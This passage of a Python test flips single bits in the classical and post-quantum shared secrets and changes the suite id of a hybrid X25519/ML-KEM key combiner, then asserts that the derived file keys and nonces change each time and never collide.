            salt, ss_cl, _flip_bit(ss_pqc, 0), ct_cl, ct_pqc, suite_id
        ),
        "ss_pqc_last": combine_hybrid_secrets(
            salt, ss_cl, _flip_bit(ss_pqc, -1, 0x80), ct_cl, ct_pqc, suite_id
        ),
        "suite_id": combine_hybrid_secrets(
            salt,
            ss_cl,
            ss_pqc,
            ct_cl,
            ct_pqc,
            int(CircuitSuiteId.HYBRID_X25519_MLKEM1024_AES256GCM),
        ),
    }

    seen_feks = {baseline.fek}
    seen_nonces = {baseline.base_nonce}
    for label, derived in variants.items():
        assert derived.fek != baseline.fek, f"FEK unchanged after flipping {label}"
        assert derived.base_nonce != baseline.base_nonce, (
            f"base_nonce unchanged after flipping {label}"
        )
        assert derived.fek not in seen_feks, f"duplicate FEK collision on {label}"
        assert derived.base_nonce not in seen_nonces, f"duplicate base_nonce collision on {label}"
        seen_feks.add(derived.fek)
        seen_nonces.add(derived.base_nonce)
